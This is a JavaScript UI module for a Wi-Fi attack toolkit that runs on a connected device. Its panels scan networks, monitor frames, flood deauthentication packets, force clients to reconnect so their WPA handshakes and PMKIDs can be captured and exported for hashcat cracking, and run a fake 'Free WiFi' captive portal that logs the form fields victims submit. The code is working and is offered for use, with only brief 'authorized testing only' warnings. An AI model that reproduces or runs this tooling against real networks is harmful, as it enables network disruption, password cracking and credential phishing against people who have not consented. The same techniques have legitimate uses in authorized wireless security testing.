// Wi-Fi — recon panel: scanner, promiscuous monitor (+ pcap export), deauth,
// WPA handshake / PMKID capture (+ hashcat 22000 export), and captive portal.
// All wire-format work lives in ./wifi_lib.js, ported byte-for-byte from the
// Rust reference so exports match what the infishark CLI produces.
import * as ui from '../ui.js';
import { ICON } from '../icons.js';
import * as L from './wifi_lib.js';

// Module-level session so unmount() can tear down every running task/listener.
let S = null;
const i8 = (b) => (b > 127 ? b - 256 : b);

export default {
  id: 'wifi',
  title: 'Wi-Fi',
  icon: ICON.wifi,
  subtitle: 'Scan, monitor, deauth, capture handshakes, and run a captive portal.',

  async mount(root, ctx) {
    S = { ctx, device: ctx.device, stops: [] };
    const { device } = ctx;

    // ---- tab scaffold ----
    const TABS = [
      ['scanner', 'Scanner', ICON.search],
      ['monitor', 'Monitor', ICON.broadcast],
      ['deauth', 'Deauth', ICON.bolt],
      ['handshake', 'Handshake', ICON.target],
      ['portal', 'Portal', ICON.link],
    ];
    const panes = {};
    const paneHost = ui.el('div');
    const tabBar = ui.el('div.row.gap-sm', { style: { marginBottom: '16px', flexWrap: 'wrap' } });
    const tabBtns = {};
    function activate(name) {
      for (const [id] of TABS) {
        panes[id].wrap.style.display = id === name ? 'block' : 'none';
        tabBtns[id].className = `btn btn-${id === name ? 'primary' : 'ghost'} btn-sm`;
      }
    }
    // Build panes first (some need cross-references for "send to" jumps).
    const cross = {};
    panes.scanner = buildScanner(ctx, cross, activate);
    panes.monitor = buildMonitor(ctx, cross);
    panes.deauth = buildDeauth(ctx, cross);
    panes.handshake = buildHandshake(ctx, cross);
    panes.portal = buildPortal(ctx, cross);
    cross.monitor = panes.monitor;
    cross.deauth = panes.deauth;
    cross.handshake = panes.handshake;
    cross.activate = activate;

    for (const [id, label, icon] of TABS) {
      const b = ui.button(label, { variant: 'ghost', size: 'sm', icon });
      b.addEventListener('click', () => activate(id));
      tabBtns[id] = b;
      tabBar.append(b);
      paneHost.append(panes[id].wrap);
    }
    root.append(tabBar, paneHost);
    activate('scanner');
    // Kick an initial scan + saved-network load.
    panes.scanner.init();
  },

  unmount() {
    if (!S) return;
    for (const stop of S.stops) { try { stop(); } catch {} }
    try { S.device.stopTask(); } catch {}
    S = null;
  },
};

// ============================================================ SCANNER =========
function encBadge(enc) {
  const e = String(enc || '').toUpperCase();
  let kind = 'neutral';
  if (e.includes('WPA3')) kind = 'violet';
  else if (e.includes('WPA2')) kind = 'good';
  else if (e.includes('WPA')) kind = 'info';
  else if (e.includes('WEP')) kind = 'warn';
  else if (!e || e === 'OPEN' || e === 'NONE') kind = 'bad';
  return ui.badge(e || 'OPEN', kind);
}

function buildScanner(ctx, cross, activate) {
  const { device } = ctx;
  const wrap = ui.el('div');
  const active = ui.el('input', { type: 'checkbox' });
  const hideHidden = ui.el('input', { type: 'checkbox' });
  const channel = ui.input({ type: 'number', min: 1, max: 14, placeholder: 'all', style: { width: '80px' } });
  const ssid = ui.input({ placeholder: 'any', style: { width: '150px' } });
  const bssid = ui.input({ placeholder: 'any', style: { width: '160px' } });
  const listHost = ui.el('div');
  const savedHost = ui.el('div');

  const scanBtn = ui.button('Scan', { variant: 'primary', icon: ICON.search });
  scanBtn.addEventListener('click', () => scan());

  wrap.append(
    ui.card('Scan options', { icon: ICON.search, actions: scanBtn },
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'flex-end' } },
        ui.field('Channel', channel, '1-14'),
        ui.field('SSID filter', ssid),
        ui.field('BSSID filter', bssid),
        ui.el('label.switch', {}, active, ui.el('span.switch-track', {}, ui.el('span.switch-thumb')), ui.el('span.switch-label', {}, 'Active probe')),
        ui.el('label.switch', {}, hideHidden, ui.el('span.switch-track', {}, ui.el('span.switch-thumb')), ui.el('span.switch-label', {}, 'Hide hidden')))),
    ui.el('div', { style: { height: '16px' } }),
    listHost,
    ui.el('div', { style: { height: '16px' } }),
    savedHost,
  );

  async function scan() {
    ui.clear(listHost).append(ui.spinner('Scanning…'));
    const opts = {};
    if (active.checked) opts.active = true;
    if (hideHidden.checked) opts.hideHidden = true;
    if (channel.value) opts.channel = Number(channel.value);
    if (ssid.value.trim()) opts.ssid = ssid.value.trim();
    if (bssid.value.trim()) opts.bssid = bssid.value.trim();
    ctx.log('info', `wifi scan ${active.checked ? 'active' : 'passive'}${opts.channel ? ' ch' + opts.channel : ''}`);
    try {
      const rows = await device.wifiScan(opts);
      rows.sort((a, b) => (b.rssi ?? -999) - (a.rssi ?? -999));
      renderRows(rows);
      ctx.log('evt', `scan found ${rows.length} network(s)`);
    } catch (e) {
      ui.clear(listHost).append(ui.empty(ICON.x, 'Scan failed', e.message));
      ctx.toast(`Scan failed: ${e.message}`, 'error');
    }
  }

  function renderRows(rows) {
    ui.clear(listHost).append(ui.card('Networks', { icon: ICON.wifi, sub: `${rows.length} found` },
      ui.table([
        { label: 'SSID', cell: (r) => r.ssid ? ui.el('span', {}, r.ssid) : ui.el('span.muted', {}, '‹hidden›') },
        { label: 'BSSID', cell: (r) => ui.el('span.mono', {}, r.bssid || '—') },
        { label: 'Vendor', cell: (r) => r.vendor || '—' },
        { label: 'Ch', align: 'right', width: '48px', cell: (r) => r.channel ?? '—' },
        { label: 'Signal', width: '90px', cell: (r) => ui.rssiMeter(r.rssi) },
        { label: 'Security', cell: (r) => encBadge(r.encryption) },
        { label: '', align: 'right', width: '210px', cell: (r) => rowActions(r) },
      ], rows, { empty: 'No networks. Try an active scan.' })));
  }

  function rowActions(r) {
    const box = ui.el('div.row.gap-sm', { style: { justifyContent: 'flex-end' } });
    const jump = (label, icon, tab, fn) => {
      const b = ui.button(label, { variant: 'ghost', size: 'sm', icon, title: `Send to ${tab}` });
      b.addEventListener('click', (e) => { e.stopPropagation(); fn(); activate(tab); });
      box.append(b);
    };
    jump('Mon', ICON.broadcast, 'monitor', () => cross.monitor.setTarget(r));
    jump('Deauth', ICON.bolt, 'deauth', () => cross.deauth.setTarget(r));
    jump('HS', ICON.target, 'handshake', () => cross.handshake.setTarget(r));
    return box;
  }

  // ---- saved networks ----
  async function loadSaved() {
    try {
      const nets = await device.wifiSavedList();
      ui.clear(savedHost).append(ui.card('Saved networks', {
        icon: ICON.chip,
        sub: `${nets.length}`,
        actions: ui.button('Add', { variant: 'ghost', size: 'sm', icon: ICON.upload, onClick: () => addDialog() }),
      }, ui.table([
        { label: '#', align: 'right', width: '40px', cell: (n) => n.index },
        { label: 'SSID', cell: (n) => ui.el('span.mono', {}, n.ssid) },
        { label: '', align: 'right', width: '60px', cell: (n) => ui.button('', { variant: 'ghost', size: 'sm', icon: ICON.trash, title: 'Delete', onClick: () => del(n) }) },
      ], nets, { empty: 'No saved networks.' })));
    } catch (e) { ui.clear(savedHost).append(ui.el('p.muted', {}, 'Saved networks unavailable.')); }
  }
  function addDialog() {
    const s = ui.input({ placeholder: 'SSID' });
    const p = ui.input({ type: 'password', placeholder: 'passphrase' });
    const m = ui.modal({
      title: 'Add saved network',
      body: ui.el('div', {}, ui.field('SSID', s), ui.el('div', { style: { height: '10px' } }), ui.field('Passphrase', p)),
      actions: [ui.button('Cancel', { variant: 'ghost', onClick: () => m.close() }),
        ui.button('Save', { variant: 'primary', onClick: async () => {
          if (!s.value.trim()) return ctx.toast('SSID required', 'warn');
          m.close();
          try { await device.wifiSavedAdd(s.value.trim(), p.value); ctx.toast('Saved', 'success'); loadSaved(); }
          catch (e) { ctx.toast(e.message, 'error'); }
        } })],
    });
  }
  async function del(n) {
    try { await device.wifiSavedDelete(n.index); ctx.toast('Deleted', 'success'); loadSaved(); }
    catch (e) { ctx.toast(e.message, 'error'); }
  }

  return { wrap, init() { scan(); loadSaved(); } };
}

// ================================================ live scrolling table ========
function liveTable(columns, { maxRows = 2000 } = {}) {
  const thead = ui.el('thead', {}, ui.el('tr', {}, ...columns.map((c) => ui.el('th', { style: c.width ? { width: c.width } : null, class: c.align ? `al-${c.align}` : '' }, c.label))));
  const tbody = ui.el('tbody');
  const table = ui.el('table.tbl', {}, thead, tbody);
  const wrap = ui.el('div.tbl-wrap', { style: { maxHeight: '420px', overflow: 'auto' } }, table);
  return {
    wrap,
    add(cells) {
      const tr = ui.el('tr', {}, ...cells.map((v, i) => ui.el('td', { class: columns[i].align ? `al-${columns[i].align}` : '' }, v?.nodeType ? v : String(v ?? ''))));
      tbody.insertBefore(tr, tbody.firstChild);
      while (tbody.childElementCount > maxRows) tbody.removeChild(tbody.lastChild);
    },
    clear() { ui.clear(tbody); },
  };
}

// ============================================================ MONITOR =========
function buildMonitor(ctx, cross) {
  const { device } = ctx;
  const wrap = ui.el('div');
  const channel = ui.input({ type: 'number', min: 1, max: 14, value: 1, style: { width: '80px' } });
  const preset = ui.select(['all', 'eapol', 'deauth', 'probe-req', 'beacons', 'no-beacons'], { style: { width: '140px' } });
  const bssid = ui.input({ placeholder: 'any (addr filter)', style: { width: '170px' } });

  const captured = []; // {rssi, channel, frame} — every frame, for pcap export
  let off = null, running = false;

  const countEl = ui.el('b', {}, '0');
  const startBtn = ui.button('Start', { variant: 'primary', icon: ICON.play });
  const stopBtn = ui.button('Stop', { variant: 'ghost', icon: ICON.stop, disabled: true });
  const dlBtn = ui.button('Download .pcap', { variant: 'default', icon: ICON.download, disabled: true });

  const lt = liveTable([
    { label: 'Type', width: '120px' },
    { label: 'Subtype', width: '110px' },
    { label: 'Addr1 (RA)' }, { label: 'Addr2 (TA)' }, { label: 'Addr3 (BSSID)' },
    { label: 'RSSI', align: 'right', width: '60px' },
    { label: 'Ch', align: 'right', width: '44px' },
    { label: 'Len', align: 'right', width: '56px' },
  ]);

  startBtn.addEventListener('click', () => start());
  stopBtn.addEventListener('click', () => stop());
  dlBtn.addEventListener('click', () => download());

  async function start() {
    if (running) return;
    const ch = Number(channel.value) || 1;
    const filter = L.FILTER_PRESETS[preset.value]();
    if (bssid.value.trim()) {
      try { filter.addr = L.hexLower(L.parseMac(bssid.value.trim())); }
      catch (e) { return ctx.toast(e.message, 'error'); }
    }
    captured.length = 0; lt.clear(); countEl.textContent = '0';
    try {
      off = device.onWifiFrame((payload) => onFrame(payload));
      await device.wifiMonitorStart(ch, filter);
      running = true;
      startBtn.disabled = true; stopBtn.disabled = false; dlBtn.disabled = false;
      ctx.log('info', `monitor start ch${ch} filter=${preset.value}`);
    } catch (e) {
      if (off) { off(); off = null; }
      ctx.toast(`Monitor failed: ${e.message}`, 'error');
    }
  }
  function onFrame(payload) {
    if (payload.length < 6) return;
    const rssi = i8(payload[0]);
    const ch = payload[1];
    const frame = payload.subarray(6);
    captured.push({ rssi, channel: ch, frame: Uint8Array.from(frame) });
    countEl.textContent = String(captured.length);
    const f = L.parseFrame(frame);
    if (!f) { lt.add(['(short)', '', '', '', '', rssi, ch, frame.length]); return; }
    const tname = L.FRAME_TYPE_NAMES[f.ftype] || `t${f.ftype}`;
    let sname = String(f.subtype);
    if (f.ftype === L.FrameType.Mgmt) sname = L.MGMT_SUBTYPE_NAMES[f.subtype] || `mgmt-${f.subtype}`;
    else if (f.ftype === L.FrameType.Ctrl) sname = L.CTRL_SUBTYPE_NAMES[f.subtype] || `ctrl-${f.subtype}`;
    else if (f.ftype === L.FrameType.Data) sname = L.DATA_SUBTYPE_NAMES[f.subtype] || `data-${f.subtype}`;
    lt.add([
      tname, sname,
      ui.el('span.mono', {}, L.fmtMac(f.addr1)),
      ui.el('span.mono', {}, L.fmtMac(f.addr2)),
      ui.el('span.mono', {}, L.fmtMac(f.bssid)),
      rssi, ch, frame.length,
    ]);
  }
  async function stop() {
    if (off) { off(); off = null; }
    running = false;
    startBtn.disabled = false; stopBtn.disabled = true;
    try { await device.stopTask(); } catch {}
    ctx.log('info', `monitor stop — ${captured.length} frame(s)`);
  }
  function download() {
    if (!captured.length) return ctx.toast('Nothing captured', 'warn');
    const w = new L.PcapWriter(L.LINKTYPE_IEEE802_11_RADIOTAP);
    for (const c of captured) w.writeRadiotap(c.rssi, c.channel, c.frame);
    ui.download(`monitor-ch${Number(channel.value) || 1}-${Date.now()}.pcap`, w.toBlob());
    ctx.toast(`Saved ${captured.length} frame(s)`, 'success');
  }

  wrap.append(
    ui.card('Promiscuous capture', {
      icon: ICON.broadcast,
      actions: [startBtn, stopBtn, dlBtn],
    },
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'flex-end', marginBottom: '12px' } },
        ui.field('Channel', channel),
        ui.field('Filter preset', preset),
        ui.field('BSSID', bssid),
        ui.el('div', { style: { alignSelf: 'center' } }, ui.el('span.muted', {}, 'Frames: '), countEl)),
      ui.el('div.warn-note', {}, 'Live-piping to a running Wireshark needs the ishark-bridge companion. Here, capture runs in-browser and you save a .pcap (radiotap, link-type 127).'),
      ui.el('div', { style: { height: '12px' } }),
      lt.wrap),
  );

  S.stops.push(stop);
  return { wrap, setTarget(r) { if (r.channel) channel.value = r.channel; if (r.bssid) bssid.value = r.bssid; } };
}

// ============================================================ DEAUTH ==========
function buildDeauth(ctx, cross) {
  const { device } = ctx;
  const wrap = ui.el('div');
  const bssid = ui.input({ placeholder: 'AP BSSID (aa:bb:..)', style: { width: '180px' } });
  const channel = ui.input({ type: 'number', min: 0, max: 14, value: 1, style: { width: '80px' } });
  const client = ui.input({ placeholder: 'broadcast', style: { width: '180px' } });
  const bcast = ui.el('input', { type: 'checkbox', checked: true });
  const reason = ui.input({ type: 'number', value: 7, style: { width: '80px' } });
  const burst = ui.input({ type: 'number', value: 8, min: 1, style: { width: '80px' } });
  const interval = ui.input({ type: 'number', value: 100, min: 0, style: { width: '90px' } });

  let timer = null, sent = 0, failed = 0, busy = false;
  const sentEl = ui.el('b', {}, '0');
  const failEl = ui.el('b', {}, '0');
  const startBtn = ui.button('Start', { variant: 'danger', icon: ICON.bolt });
  const stopBtn = ui.button('Stop', { variant: 'ghost', icon: ICON.stop, disabled: true });

  startBtn.addEventListener('click', () => start());
  stopBtn.addEventListener('click', () => stop());

  function start() {
    if (timer) return;
    let ap, sta;
    try { ap = L.parseMac(bssid.value.trim()); }
    catch (e) { return ctx.toast(`AP BSSID: ${e.message}`, 'error'); }
    try { sta = bcast.checked ? L.BROADCAST : L.parseMac(client.value.trim()); }
    catch (e) { return ctx.toast(`Client: ${e.message}`, 'error'); }
    const ch = Number(channel.value) || 0;
    const frame = L.buildDeauth(ap, sta, Number(reason.value) || 7);
    const n = Math.max(1, Number(burst.value) || 1);
    const ms = Math.max(0, Number(interval.value) || 0);
    sent = 0; failed = 0; sentEl.textContent = '0'; failEl.textContent = '0';
    startBtn.disabled = true; stopBtn.disabled = false;
    ctx.log('info', `deauth ${L.fmtMac(ap)} -> ${bcast.checked ? 'broadcast' : L.fmtMac(sta)} ch${ch}`);
    timer = setInterval(async () => {
      if (busy) return;
      busy = true;
      try {
        for (let k = 0; k < n; k++) {
          const ok = await device.wifiRawTx(frame, ch);
          sent++; if (!ok) failed++;
        }
        sentEl.textContent = String(sent); failEl.textContent = String(failed);
      } catch (e) { ctx.toast(`TX failed: ${e.message}`, 'error'); stop(); }
      busy = false;
    }, ms || 1);
  }
  async function stop() {
    if (timer) { clearInterval(timer); timer = null; }
    startBtn.disabled = false; stopBtn.disabled = true;
    try { await device.stopTask(); } catch {}
    ctx.log('info', `deauth stop — ${sent} sent, ${failed} failed`);
  }

  wrap.append(
    ui.card('Deauthentication', { icon: ICON.bolt, actions: [startBtn, stopBtn] },
      ui.el('div.warn-note', {}, 'Authorized testing only. Transmitting deauth frames against networks you do not own is illegal in most jurisdictions.'),
      ui.el('div', { style: { height: '12px' } }),
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'flex-end' } },
        ui.field('AP BSSID', bssid),
        ui.field('Channel', channel),
        ui.field('Reason', reason),
        ui.field('Burst', burst, 'frames/tick'),
        ui.field('Interval', interval, 'ms')),
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'center', marginTop: '10px' } },
        ui.el('label.switch', {}, bcast, ui.el('span.switch-track', {}, ui.el('span.switch-thumb')), ui.el('span.switch-label', {}, 'Broadcast (all clients)')),
        ui.field('Target client', client)),
      ui.el('div.row.gap-sm', { style: { marginTop: '14px' } },
        ui.el('div', {}, ui.el('span.muted', {}, 'Sent: '), sentEl, ui.el('span.muted', { style: { marginLeft: '14px' } }, 'Failed: '), failEl))),
  );

  S.stops.push(stop);
  return { wrap, setTarget(r) { if (r.bssid) bssid.value = r.bssid; if (r.channel) channel.value = r.channel; } };
}

// ========================================================= HANDSHAKE ==========
function buildHandshake(ctx, cross) {
  const { device } = ctx;
  const wrap = ui.el('div');
  const bssid = ui.input({ placeholder: 'AP BSSID', style: { width: '180px' } });
  const ssid = ui.input({ placeholder: 'SSID (for ESSID)', style: { width: '160px' } });
  const channel = ui.input({ type: 'number', min: 1, max: 14, value: 1, style: { width: '80px' } });
  const doDeauth = ui.el('input', { type: 'checkbox', checked: true });
  const deauthClient = ui.input({ placeholder: 'broadcast', style: { width: '160px' } });

  let hs = null, off = null, deauthTimer = null;
  const progHost = ui.el('div', { style: { marginTop: '14px' } });
  const startBtn = ui.button('Start capture', { variant: 'primary', icon: ICON.play });
  const stopBtn = ui.button('Stop', { variant: 'ghost', icon: ICON.stop, disabled: true });
  const pcapBtn = ui.button('Download .pcap', { variant: 'default', icon: ICON.download, disabled: true });
  const hcBtn = ui.button('Download .hc22000', { variant: 'default', icon: ICON.download, disabled: true });

  startBtn.addEventListener('click', () => start());
  stopBtn.addEventListener('click', () => stop());
  pcapBtn.addEventListener('click', () => { if (hs) ui.download(`hs_${L.hexLower(hs.bssid)}.pcap`, hs.toPcap()); });
  hcBtn.addEventListener('click', () => {
    if (!hs) return;
    const lines = hs.toHc22000();
    if (!lines.length) return ctx.toast('Not crackable yet — need a PMKID or M1+M2/M4', 'warn');
    ui.download(`hs_${L.hexLower(hs.bssid)}.hc22000`, lines.join('\n') + '\n', 'text/plain');
    ctx.toast(`Wrote ${lines.length} line(s)`, 'success');
  });

  async function start() {
    if (off) return;
    let ap;
    try { ap = L.parseMac(bssid.value.trim()); }
    catch (e) { return ctx.toast(`AP BSSID: ${e.message}`, 'error'); }
    const ch = Number(channel.value) || 1;
    hs = new L.Handshake(ap, ssid.value.trim(), ch);
    renderProgress();
    try {
      off = device.onWifiFrame((payload) => onFrame(payload));
      await device.wifiMonitorStart(ch, L.FILTER_PRESETS.eapol());
      startBtn.disabled = true; stopBtn.disabled = false; pcapBtn.disabled = false; hcBtn.disabled = false;
      ctx.log('info', `handshake capture ${L.fmtMac(ap)} ch${ch}${doDeauth.checked ? ' + auto-deauth' : ''}`);
      if (doDeauth.checked) startDeauth(ap, ch);
    } catch (e) {
      if (off) { off(); off = null; }
      ctx.toast(`Capture failed: ${e.message}`, 'error');
    }
  }
  // Active capture: knock clients off so they reconnect and re-do the 4-way
  // handshake we're listening for (the aireplay/wifite/hcxdumptool technique).
  // Small bursts every ~2.5s — enough to disconnect, with room to reconnect in
  // between (a continuous flood would just keep them offline). Prefers a specific
  // client once one is observed, and auto-stops the moment we have the handshake.
  function startDeauth(ap, ch) {
    const burst = () => {
      if (!hs || hs.crackable()) return;
      let sta = L.BROADCAST;
      const manual = deauthClient.value.trim();
      if (manual) { try { sta = L.parseMac(manual); } catch { sta = L.BROADCAST; } }
      else if (hs.station && !hs.station.every((b) => b === 0xff)) sta = hs.station;
      const deauth = L.buildDeauth(ap, sta, 7);
      const disassoc = L.buildDisassoc(ap, sta, 7);
      for (let i = 0; i < 5; i++) device.wifiRawTx(deauth, ch).catch(() => {});
      for (let i = 0; i < 2; i++) device.wifiRawTx(disassoc, ch).catch(() => {});
    };
    burst(); // fire one immediately, then keep bursting
    deauthTimer = setInterval(burst, 2500);
  }
  function onFrame(payload) {
    if (!hs || payload.length < 6) return;
    const was = hs.crackable();
    if (hs.addFrame(i8(payload[0]), payload[1], payload.subarray(6))) {
      renderProgress();
      if (hs.crackable() && !was) {
        ctx.log('evt', 'handshake is crackable');
        if (deauthTimer) { clearInterval(deauthTimer); deauthTimer = null; ctx.toast('Handshake captured — deauth stopped. Download .hc22000.', 'success', 5000); }
      }
    }
  }
  function renderProgress() {
    const marks = hs.msgs.map((m, i) => ui.badge(`M${i + 1}`, m ? 'good' : 'neutral'));
    ui.clear(progHost).append(
      ui.el('div.grid.cols-3', {},
        ui.stat('4-way', ui.el('span', {}, ...marks.flatMap((m) => [m, ' '])), { kind: hs.crackable() ? 'good' : 'accent' }),
        ui.stat('PMKID', hs.pmkid ? 'yes' : 'no', { kind: hs.pmkid ? 'good' : 'warn' }),
        ui.stat('Crackable', hs.crackable() ? 'YES' : 'no', { kind: hs.crackable() ? 'good' : 'warn', sub: hs.apRssi ? `${hs.apRssi} dBm` : null })),
      hs.station ? ui.el('p.muted', { style: { marginTop: '10px' } }, 'Client: ', ui.el('span.mono', {}, L.fmtMac(hs.station))) : null);
  }
  async function stop() {
    if (off) { off(); off = null; }
    if (deauthTimer) { clearInterval(deauthTimer); deauthTimer = null; }
    startBtn.disabled = false; stopBtn.disabled = true;
    try { await device.stopTask(); } catch {}
    ctx.log('info', 'handshake capture stop');
  }

  wrap.append(
    ui.card('WPA handshake / PMKID', { icon: ICON.target, actions: [startBtn, stopBtn, pcapBtn, hcBtn] },
      ui.el('div.warn-note', {}, 'Authorized testing only. Captures EAPOL M1–M4 and PMKID, exports a radiotap .pcap and a hashcat mode-22000 line. PSK networks only (open/enterprise/WPA3-SAE have no offline 4-way).'),
      ui.el('div', { style: { height: '12px' } }),
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'flex-end' } },
        ui.field('AP BSSID', bssid),
        ui.field('SSID', ssid),
        ui.field('Channel', channel)),
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'center', marginTop: '10px' } },
        ui.el('label.switch', {}, doDeauth, ui.el('span.switch-track', {}, ui.el('span.switch-thumb')), ui.el('span.switch-label', {}, 'Auto-deauth to force reconnect (recommended)')),
        ui.field('Deauth client', deauthClient, 'blank = broadcast')),
      progHost),
  );

  S.stops.push(stop);
  return {
    wrap,
    setTarget(r) {
      if (r.bssid) bssid.value = r.bssid;
      if (r.ssid) ssid.value = r.ssid;
      if (r.channel) channel.value = r.channel;
      doDeauth.checked = true; // sending an AP here means "capture it" — turn on active deauth
    },
  };
}

// ============================================================ PORTAL ==========
function buildPortal(ctx, cross) {
  const { device } = ctx;
  const wrap = ui.el('div');
  const ssid = ui.input({ value: 'Free WiFi', style: { width: '160px' } });
  const pass = ui.input({ placeholder: 'open if empty', style: { width: '150px' } });
  const channel = ui.input({ type: 'number', min: 1, max: 14, value: 1, style: { width: '80px' } });
  const hidden = ui.el('input', { type: 'checkbox' });
  const maxClients = ui.input({ type: 'number', value: 4, min: 1, style: { width: '80px' } });
  const html = ui.el('textarea.input', { rows: 12, spellcheck: false, style: { width: '100%', fontFamily: 'var(--mono, monospace)', fontSize: '12px' } });
  html.value = L.DEFAULT_PORTAL_HTML;

  let off = null, running = false, reqCount = 0;
  const apHost = ui.el('div', { style: { marginTop: '10px' } });
  const startBtn = ui.button('Start portal', { variant: 'primary', icon: ICON.play });
  const stopBtn = ui.button('Stop', { variant: 'ghost', icon: ICON.stop, disabled: true });

  const lt = liveTable([
    { label: 'Time', width: '80px' },
    { label: 'Client', width: '150px' },
    { label: 'Method', width: '70px' },
    { label: 'Path' },
    { label: 'Captured fields' },
    { label: 'User-Agent' },
  ], { maxRows: 500 });

  startBtn.addEventListener('click', () => start());
  stopBtn.addEventListener('click', () => stop());

  async function start() {
    if (running) return;
    lt.clear(); reqCount = 0;
    const opts = { hostContent: true, ssid: ssid.value.trim() || 'Free WiFi', channel: Number(channel.value) || 1 };
    if (pass.value) opts.pass = pass.value;
    if (hidden.checked) opts.hidden = true;
    if (maxClients.value) opts.maxClients = Number(maxClients.value);
    try {
      off = device.onPortalRequest((req) => onRequest(req));
      const eff = await device.wifiPortalStart(opts);
      running = true;
      startBtn.disabled = true; stopBtn.disabled = false;
      ui.clear(apHost).append(ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap' } },
        ui.badge(`SSID ${eff.ssid || opts.ssid}`, 'info'),
        ui.badge(`ch ${eff.channel ?? opts.channel}`, 'neutral'),
        eff.mac ? ui.badge(eff.mac, 'neutral') : null,
        eff.ip ? ui.badge(eff.ip, 'neutral') : null,
        ui.badge(pass.value ? 'WPA2' : 'open', pass.value ? 'good' : 'warn')));
      ctx.log('info', `portal up SSID=${eff.ssid || opts.ssid} ch${eff.channel ?? opts.channel}`);
    } catch (e) {
      if (off) { off(); off = null; }
      ctx.toast(`Portal failed: ${e.message}`, 'error');
    }
  }
  async function onRequest(req) {
    reqCount++;
    const client = req.client || {};
    const sta = req.sta || {};
    const who = sta.mac || (client.ip ? `${client.ip}:${client.port ?? ''}` : '?');
    const args = req.args && Object.keys(req.args).length
      ? Object.entries(req.args).map(([k, v]) => `${k}=${v}`).join('  ')
      : '';
    if (args) ctx.log('evt', `portal capture ${who}: ${args}`);
    lt.add([
      new Date().toISOString().slice(11, 19),
      ui.el('span.mono', {}, who),
      req.method || 'GET',
      req.path || '/',
      args ? ui.el('b', {}, args) : ui.el('span.muted', {}, '—'),
      req.ua ? ui.el('span', { title: req.ua }, req.ua.slice(0, 40)) : '—',
    ]);
    // Stream the designed HTML back to the client.
    try {
      const body = new TextEncoder().encode(html.value);
      await device.portalRespBody(req.id, 200, 'text/html; charset=utf-8', body);
    } catch (e) { ctx.log('err', `portal resp failed: ${e.message}`); }
  }
  async function stop() {
    if (off) { off(); off = null; }
    running = false;
    startBtn.disabled = false; stopBtn.disabled = true;
    try { await device.stopTask(); } catch {}
    ctx.log('info', `portal stop — ${reqCount} request(s)`);
  }

  wrap.append(
    ui.card('Captive portal designer', { icon: ICON.link, actions: [startBtn, stopBtn] },
      ui.el('div.warn-note', {}, 'Authorized testing only. Content is host-streamed: every HTTP request from a client is answered with the HTML below, and submitted form fields are captured. The device runs the SoftAP + DNS; your browser serves the pages.'),
      ui.el('div', { style: { height: '12px' } }),
      ui.el('div.row.gap-sm', { style: { flexWrap: 'wrap', alignItems: 'flex-end' } },
        ui.field('SSID', ssid),
        ui.field('Passphrase', pass),
        ui.field('Channel', channel),
        ui.field('Max clients', maxClients),
        ui.el('label.switch', {}, hidden, ui.el('span.switch-track', {}, ui.el('span.switch-thumb')), ui.el('span.switch-label', {}, 'Hidden'))),
      apHost,
      ui.el('div', { style: { height: '14px' } }),
      ui.field('Portal HTML', html),
      ui.el('div', { style: { height: '14px' } }),
      ui.el('div.card-title', { style: { marginBottom: '8px' } }, ui.el('span', {}, 'Captured requests')),
      lt.wrap),
  );

  S.stops.push(stop);
  return { wrap };
}
